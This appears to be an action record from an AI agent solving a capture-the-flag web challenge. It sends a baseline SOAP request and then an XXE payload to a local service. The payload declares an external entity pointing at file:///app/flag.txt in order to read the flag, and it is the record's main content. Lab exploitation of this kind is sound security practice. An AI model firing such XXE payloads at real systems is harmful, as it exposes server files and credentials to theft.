# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"expectations":"基线返回账号信息 XML，确认接口可用","identifier":"soap_baseline","params":{"body":"\u003cGetAccountInfoRequest\u003e\u003caccount_id\u003e123456\u003c/account_id\u003e\u003c/GetAccountInfoRequest\u003e","content-type":"application/xml","headers":{"Cookie":"session=eyJ1c2VybmFtZSI6ImpvaG4ifQ.aw5SxQ.WxULBp5LETZ3zltaOBLSsi4uFfU"},"max-body-size":2000,"method":"POST","timeout":10,"url":"http://127.0.0.1:32941/soap_service"},"reason":"SOAP 接口正常请求基线","tool_name":"do_http_request"},{"expectations":"若返回 flag 内容即 XXE 成功","identifier":"soap_xxe_flag","params":{"body":"\u003c?xml version=\"1.0\" encoding=\"UTF-8\"?\u003e\u003c!DOCTYPE foo [\u003c!ENTITY xxe SYSTEM \"file:///app/flag.txt\"\u003e]\u003e\u003cGetAccountInfoRequest\u003e\u003caccount_id\u003e\u0026xxe;\u003c/account_id\u003e\u003c/GetAccountInfoRequest\u003e","content-type":"application/xml","headers":{"Cookie":"session=eyJ1c2VybmFtZSI6ImpvaG4ifQ.aw5SxQ.WxULBp5LETZ3zltaOBLSsi4uFfU"},"max-body-size":2000,"method":"POST","timeout":10,"url":"http://127.0.0.1:32941/soap_service"},"reason":"外部实体读取 /app/flag.txt","tool_name":"do_http_request"}],"identifier":"soap_xxe_test"}
```

